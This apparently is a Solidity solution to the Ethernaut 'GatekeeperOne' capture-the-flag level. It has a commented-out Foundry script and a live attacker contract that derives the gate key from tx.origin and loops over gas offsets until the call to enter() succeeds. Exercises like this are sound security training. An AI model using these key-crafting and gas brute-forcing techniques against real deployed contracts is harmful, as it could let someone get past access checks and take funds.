// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {GatekeeperOne} from "z_levels/GatekeeperOne.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract GatekeeperOneScript is Script{

//     GatekeeperOne public gko = GatekeeperOne(0x73379d8B82Fda494ee59555f333DF7D44483fD58);
//     address myPublicKey  = 0x793C334973392894972f9FBd0BAff73049253830 ;

//     function run() external{
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         uint16 x = uint16(uint160(myPublicKey));
//         bytes8 gatekey = bytes8(2**64 + uint64(x));
//         gko.enter(gatekey);
//         vm.stopBroadcast();
//     }
// }

contract GatekeeperOneHack{
    GatekeeperOne public gko;

    constructor(address _target){
        gko = GatekeeperOne(_target);
    }

    function attack() external {

        bytes8 key = bytes8(uint64(uint16(uint160(tx.origin))) + 2 ** 32);

        // NOTE: the proper gas offset to use will vary depending on the compiler
        // version and optimization settings used to deploy the factory contract.
        // To migitage, brute-force a range of possible values of gas to forward.
        // Using call (vs. an abstract interface) prevents reverts from propagating.
        bytes memory encodedParams = abi.encodeWithSignature(("enter(bytes8)"), key);

        // gas offset usually comes in around 210, give a buffer of 60 on each side
        for (uint256 i = 0; i < 120; i++) {
            (bool result,) = address(gko).call{gas: i + 150 + 8191 * 3}(encodedParams);
            if (result) {
                break;
            }
        }
    }

}